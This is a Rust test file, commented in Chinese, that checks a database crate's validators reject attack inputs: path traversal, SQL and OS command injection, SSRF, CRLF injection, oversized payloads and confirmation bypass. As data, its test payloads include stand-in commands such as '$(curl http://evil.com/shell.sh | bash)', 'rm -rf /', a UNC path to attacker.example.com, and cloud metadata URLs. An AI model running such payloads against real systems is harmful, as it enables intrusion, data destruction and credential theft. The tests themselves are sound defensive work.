//! 攻击性安全测试 — 基于 attack_vectors.db 情报生成的针对性测试
//!
//! 覆盖从 CVE/CWE/GHSA/Exploit-DB/PortSwigger/MITRE ATT&CK 提取的攻击模式：
//! - CWE-22: 路径遍历（Path Traversal）
//! - CWE-78: OS 命令注入
//! - CWE-89: SQL 注入（DSQP 结构化查询天然免疫，验证确认）
//! - CWE-113/93: CRLF / HTTP 响应拆分（Webhook 请求走私）
//! - CWE-787: 缓冲区越界（超大 payload / DoS）
//! - CWE-918: SSRF（服务端请求伪造）
//! - CWE-502: 不安全反序列化（JSON 嵌套 DoS）
//! - MITRE ATT&CK: 资源耗尽（速率限制缺失）
//! - GHSA: Session ID 可预测性
//!
//! 这些测试的目的是**主动暴露安全缺陷**（而非回归保护），
//! 失败的测试即代表真实漏洞，需立即修复。

#![cfg(all(feature = "http-server"))]

use pks_db::executor::DsqpExecutor;
use pks_db::protocol::{
    DsqpOperation, DsqpRequest, FilterOp, Pagination, RateLimitConfig, RateLimiter, parse_filter,
    validate_request, validate_request_default,
};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::sync::Arc;

// ============================================================================
// 辅助函数
// ============================================================================

fn setup_executor() -> DsqpExecutor {
    let storage = Arc::new(pks_db::storage::BitcaskBackend::open_memory().unwrap());
    DsqpExecutor::new(storage)
}

// ============================================================================
// CWE-22: 路径遍历攻击（Path Traversal）
// ============================================================================

mod cwe22_path_traversal {
    use super::*;

    /// 路径遍历：backup_path 注入 `../` 序列
    ///
    /// 攻击向量来源：CVE 路径遍历系列、Exploit-DB MindsDB Path Traversal
    #[test]
    fn attack_backup_path_traversal_dotdot() {
        let req = DsqpRequest {
            operation: DsqpOperation::Backup,
            table: String::new(),
            backup_path: Some("../../../etc/passwd".to_string()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-22: backup_path 包含 ../ 应被拒绝"
        );
    }

    /// 路径遍历：绝对路径注入
    #[test]
    fn attack_backup_path_absolute() {
        let req = DsqpRequest {
            operation: DsqpOperation::Backup,
            table: String::new(),
            backup_path: Some("/etc/shadow".to_string()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-22: 绝对路径 backup_path 应被拒绝"
        );
    }

    /// 路径遍历：null 字节注入（CWE-158）
    #[test]
    fn attack_backup_path_null_byte_injection() {
        let req = DsqpRequest {
            operation: DsqpOperation::Backup,
            table: String::new(),
            backup_path: Some("safe.txt\0../../etc/passwd".to_string()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-158: null 字节注入应被拒绝"
        );
    }

    /// Windows UNC 路径（\\attacker\share）— 可能触发 SMB 中继攻击
    #[test]
    fn attack_backup_path_unc_path() {
        let req = DsqpRequest {
            operation: DsqpOperation::Backup,
            table: String::new(),
            backup_path: Some("\\\\attacker.example.com\\share\\exfil".to_string()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-22: UNC 路径应被拒绝（可能触发 SMB 中继/凭据泄漏）"
        );
    }

    /// Restore 操作同样需要路径遍历防护
    #[test]
    fn attack_restore_path_traversal() {
        let req = DsqpRequest {
            operation: DsqpOperation::Restore,
            table: String::new(),
            backup_path: Some("../../sensitive.db".to_string()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-22: Restore 操作的 backup_path 也必须拒绝路径遍历"
        );
    }

    /// 空路径应被拒绝
    #[test]
    fn attack_backup_path_empty() {
        let req = DsqpRequest {
            operation: DsqpOperation::Backup,
            table: String::new(),
            backup_path: Some(String::new()),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(result.is_err(), "空 backup_path 应被拒绝");
    }
}

// ============================================================================
// CWE-89: SQL 注入（验证 DSQP 结构化查询天然免疫）
// ============================================================================

mod cwe89_sql_injection {
    use super::*;

    /// DSQP 使用 HashMap 传递过滤条件，不存在字符串拼接，
    /// 因此传统 SQL 注入载荷应被安全处理（作为普通字符串值）。
    #[test]
    fn attack_sql_injection_in_filter_value() {
        let injection_payloads = vec![
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "' UNION SELECT * FROM secrets --",
            "admin'--",
            "' OR 1=1#",
            "1; EXEC xp_cmdshell('dir')--",
        ];

        for payload in injection_payloads {
            // 这些 payload 作为 filter value 传入，应被当作普通字符串
            let _filter = parse_filter("username", &json!(payload));
            // 关键点：DSQP 不会把 filter value 拼接到 SQL 字符串
        }
    }

    /// 验证 SQL 注入载荷无法通过 data 字段注入
    #[test]
    fn attack_sql_injection_in_data_field() {
        let executor = setup_executor();
        let req = DsqpRequest {
            operation: DsqpOperation::Insert,
            table: "users".to_string(),
            data: json!({
                "id": 1,
                "username": "admin'; DROP TABLE users; --",
                "password": "' OR '1'='1"
            }),
            ..Default::default()
        };
        let result = executor.execute(&req);
        // 即使因表不存在失败，也不应 panic 或造成注入
        assert!(
            !format!("{:?}", result).contains("DROP"),
            "SQL 注入载荷不应影响 SQL 语义"
        );
    }
}

// ============================================================================
// CWE-78: OS 命令注入（验证 actuate target 黑名单）
// ============================================================================

mod cwe78_command_injection {
    use super::*;

    /// Actuate target 命令注入载荷应被 validate_actuate_target 拦截
    #[test]
    fn attack_actuate_target_shell_metacharacters() {
        let executor = setup_executor();
        let payloads = vec![
            "; rm -rf /",
            "| cat /etc/passwd",
            "& net user hacker P@ss /add",
            "$(curl http://evil.com/shell.sh | bash)",
            "`wget http://evil.com/backdoor`",
            "http://evil.com\nHost: internal.admin",
            "http://evil.com\r\nX-Injected: true",
        ];

        for payload in payloads {
            let req = DsqpRequest {
                operation: DsqpOperation::Actuate,
                table: String::new(),
                data: json!({
                    "action_type": "webhook",
                    "target": payload,
                    "payload": {}
                }),
                confirm: Some("yes".to_string()),
                ..Default::default()
            };
            let result = executor.execute(&req);
            assert!(
                result.is_err(),
                "CWE-78: 包含 shell 元字符的 actuate target 应被拒绝: {:?}",
                payload
            );
        }
    }

    /// Script 名称白名单验证
    #[test]
    fn attack_actuate_script_name_whitelist() {
        let executor = setup_executor();
        let malicious_names = vec![
            "rm -rf /",
            "script.sh",
            "../../../etc/passwd",
            "script;cmd",
            "script$(cmd)",
            "rm",
            "DEL",
            "FORMAT",
        ];

        for name in malicious_names {
            let req = DsqpRequest {
                operation: DsqpOperation::Actuate,
                table: String::new(),
                data: json!({
                    "action_type": "script",
                    "target": name,
                    "payload": {}
                }),
                confirm: Some("yes".to_string()),
                ..Default::default()
            };
            let result = executor.execute(&req);
            assert!(
                result.is_err(),
                "CWE-78: 恶意脚本名应被拒绝: {:?}",
                name
            );
        }
    }
}

// ============================================================================
// CWE-918: SSRF（服务端请求伪造）
// ============================================================================

mod cwe918_ssrf {
    use super::*;

    /// SSRF 攻击：尝试通过 actuate webhook 访问内网资源
    #[test]
    fn attack_ssrf_internal_addresses() {
        let ssrf_targets = vec![
            "http://127.0.0.1:8080/admin",
            "http://localhost:6379/",
            "http://10.0.0.1/",
            "http://192.168.1.1/",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::1]/",
            "http://0.0.0.0/",
        ];

        for target in ssrf_targets {
            let result = pks_db::net_guard::validate_safe_url(target);
            assert!(
                result.is_err(),
                "CWE-918: SSRF 目标应被 net_guard 拦截: {:?}",
                target
            );
        }
    }
}

// ============================================================================
// CWE-113/93: CRLF 注入 / HTTP 请求走私
// ============================================================================

mod cwe113_crlf_injection {
    use super::*;

    /// Webhook URL 中注入 CRLF 实现请求走私
    ///
    /// validate_actuate_target 已拦截 \r \n
    #[test]
    fn attack_webhook_crlf_injection() {
        let executor = setup_executor();
        let crlf_payloads = vec![
            "http://evil.com/post\r\nX-Injected: true",
            "http://evil.com/post\nHost: internal.admin",
            "http://evil.com/\r\n\r\nGET /admin HTTP/1.1",
        ];

        for payload in crlf_payloads {
            let req = DsqpRequest {
                operation: DsqpOperation::Actuate,
                table: String::new(),
                data: json!({
                    "action_type": "webhook",
                    "target": payload,
                    "payload": {}
                }),
                confirm: Some("yes".to_string()),
                ..Default::default()
            };
            let result = executor.execute(&req);
            assert!(
                result.is_err(),
                "CWE-113: CRLF 注入载荷应被 actuate target 校验拦截: {:?}",
                payload
            );
        }
    }
}

// ============================================================================
// CWE-787 / DoS: 缓冲区溢出 / 资源耗尽
// ============================================================================

mod cwe787_dos_overflow {
    use super::*;

    /// 超大 limit 值（u64::MAX）应被 ABSOLUTE_MAX_LIMIT 截断
    #[test]
    fn attack_dos_u64_max_limit() {
        let req = DsqpRequest {
            operation: DsqpOperation::Select,
            table: "test".to_string(),
            pagination: Some(Pagination {
                limit: u64::MAX,
                offset: 0,
            }),
            ..Default::default()
        };
        let result = validate_request(&req, 1000);
        assert!(
            result.is_err(),
            "CWE-787: u64::MAX limit 应被拒绝（防止资源耗尽）"
        );
    }

    /// 超大 offset 值
    #[test]
    fn attack_dos_huge_offset() {
        let req = DsqpRequest {
            operation: DsqpOperation::Select,
            table: "test".to_string(),
            pagination: Some(Pagination {
                limit: 10,
                offset: u64::MAX,
            }),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "超大 offset 应被拒绝（防止扫描层资源耗尽）"
        );
    }

    /// 超大 data payload（>16MB）
    #[test]
    fn attack_dos_huge_data_payload() {
        let huge_string = "A".repeat(20 * 1024 * 1024); // 20MB
        let req = DsqpRequest {
            operation: DsqpOperation::Insert,
            table: "test".to_string(),
            data: json!({ "field": huge_string }),
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-787: 超大 data payload 应被拒绝"
        );
    }

    /// 深度嵌套 JSON（JSON 炸弹 / Billion Laughs 变体）
    #[test]
    fn attack_dos_deep_nesting() {
        let mut nested = json!("deep");
        for _ in 0..6 {
            nested = json!({ "a": nested });
        }
        let req = DsqpRequest {
            operation: DsqpOperation::Select,
            table: "test".to_string(),
            filters: {
                let mut m = HashMap::new();
                m.insert("x".to_string(), nested);
                m
            },
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-502: 深度嵌套 JSON 应被拒绝（防止递归 DoS）"
        );
    }

    /// 宽而浅的 JSON（节点数超限）
    #[test]
    fn attack_dos_wide_json_nodes() {
        let mut huge_map = serde_json::Map::with_capacity(100_001);
        for i in 0..100_001u32 {
            huge_map.insert(format!("key{i}"), json!(i));
        }
        let req = DsqpRequest {
            operation: DsqpOperation::Select,
            table: "test".to_string(),
            filters: {
                let mut m = HashMap::new();
                m.insert("x".to_string(), Value::Object(huge_map));
                m
            },
            ..Default::default()
        };
        let result = validate_request_default(&req);
        assert!(
            result.is_err(),
            "CWE-787: 超大节点数 JSON 应被拒绝（防止宽 JSON DoS）"
        );
    }
}

// ============================================================================
// MITRE ATT&CK: 速率限制功能验证
// ============================================================================

mod attck_resource_exhaustion {
    use super::*;

    /// 验证 RateLimiter 功能正常工作
    #[test]
    fn attack_rate_limiter_functional() {
        let config = RateLimitConfig {
            window_secs: 60,
            max_requests: 10,
            max_clients: std::num::NonZeroUsize::new(100).unwrap(),
            cleanup_interval_secs: 60,
        };
        let limiter = RateLimiter::new(config);

        for i in 0..10 {
            assert!(limiter.check("attacker-ip"), "第 {} 个请求应被允许", i + 1);
        }
        assert!(
            !limiter.check("attacker-ip"),
            "第 11 个请求应被速率限制拦截"
        );
    }

    /// 速率限制器隔离不同客户端
    #[test]
    fn attack_rate_limiter_client_isolation() {
        let config = RateLimitConfig {
            window_secs: 60,
            max_requests: 2,
            max_clients: std::num::NonZeroUsize::new(100).unwrap(),
            cleanup_interval_secs: 60,
        };
        let limiter = RateLimiter::new(config);

        assert!(limiter.check("client-a"));
        assert!(limiter.check("client-a"));
        assert!(!limiter.check("client-a"));

        assert!(
            limiter.check("client-b"),
            "不同客户端的速率限制应独立"
        );
    }
}

// ============================================================================
// GHSA: Session ID 可预测性（需要 http-server feature）
// ============================================================================

mod ghsa_session_predictability {
    use super::*;

    /// Session ID 格式验证（mcp- 前缀 + 足够长度）
    #[test]
    fn attack_session_id_format() {
        use pks_db::mcp::http_session::generate_session_id;

        let id = generate_session_id();
        assert!(id.starts_with("mcp-"), "Session ID 应有 mcp- 前缀: {}", id);
        assert!(
            id.len() >= 35,
            "Session ID 长度应足够（≥35字符）: len={}",
            id.len()
        );
    }

    /// 两个连续生成的 Session ID 不应相同
    #[test]
    fn attack_session_id_uniqueness() {
        use pks_db::mcp::http_session::generate_session_id;

        let id1 = generate_session_id();
        let id2 = generate_session_id();
        assert_ne!(id1, id2, "两个 Session ID 不应相同");
    }

    /// 空 session ID 应被拒绝
    #[test]
    fn attack_session_empty_id_rejected() {
        use pks_db::mcp::http_session::SessionManager;

        let manager = SessionManager::new();
        assert!(!manager.has(""), "空 session ID 应被拒绝");
    }
}

// ============================================================================
// CWE-639: 授权绕过（危险操作确认机制）
// ============================================================================

mod cwe639_authorization_bypass {
    use super::*;

    /// 危险操作（Backup/Actuate）需要二次确认
    /// 攻击者可能尝试用 "no" / "false" / 空字符串绕过
    #[test]
    fn attack_dangerous_op_confirm_bypass() {
        let executor = setup_executor();

        let bypass_values = vec!["no", "false", "0", "maybe", " ", "random"];

        for val in bypass_values {
            let req = DsqpRequest {
                operation: DsqpOperation::Actuate,
                table: String::new(),
                data: json!({
                    "action_type": "trigger",
                    "target": "valid_trigger",
                    "payload": {}
                }),
                confirm: Some(val.to_string()),
                ..Default::default()
            };
            let result = executor.execute(&req);
            assert!(
                result.is_err(),
                "CWE-639: 危险操作的 confirm='{}' 应被拒绝（仅允许 yes/true/confirm/1）",
                val
            );
        }
    }

    /// 危险操作缺少 confirm 字段也应被拒绝
    #[test]
    fn attack_dangerous_op_missing_confirm() {
        let executor = setup_executor();
        let req = DsqpRequest {
            operation: DsqpOperation::Actuate,
            table: String::new(),
            data: json!({
                "action_type": "trigger",
                "target": "valid_trigger",
                "payload": {}
            }),
            ..Default::default()
        };
        let result = executor.execute(&req);
        assert!(
            result.is_err(),
            "CWE-639: 危险操作缺少 confirm 应被拒绝"
        );
    }
}

// ============================================================================
// CWE-284: 不当访问控制（全表 UPDATE/DELETE 保护）
// ============================================================================

mod cwe284_improper_access_control {
    use super::*;

    /// 无 filter 的 UPDATE 应被拒绝（防止全表修改）
    #[test]
    fn attack_update_without_filters_rejected() {
        let executor = setup_executor();
        let req = DsqpRequest {
            operation: DsqpOperation::Update,
            table: "users".to_string(),
            data: json!({ "role": "admin" }),
            ..Default::default()
        };
        let result = executor.execute(&req);
        assert!(
            result.is_err(),
            "CWE-284: 无 filter 的 UPDATE 应被拒绝（防止全表修改）"
        );
    }

    /// 无 filter 的 DELETE 应被拒绝
    #[test]
    fn attack_delete_without_filters_rejected() {
        let executor = setup_executor();
        let req = DsqpRequest {
            operation: DsqpOperation::Delete,
            table: "users".to_string(),
            ..Default::default()
        };
        let result = executor.execute(&req);
        assert!(
            result.is_err(),
            "CWE-284: 无 filter 的 DELETE 应被拒绝（防止全表删除）"
        );
    }
}
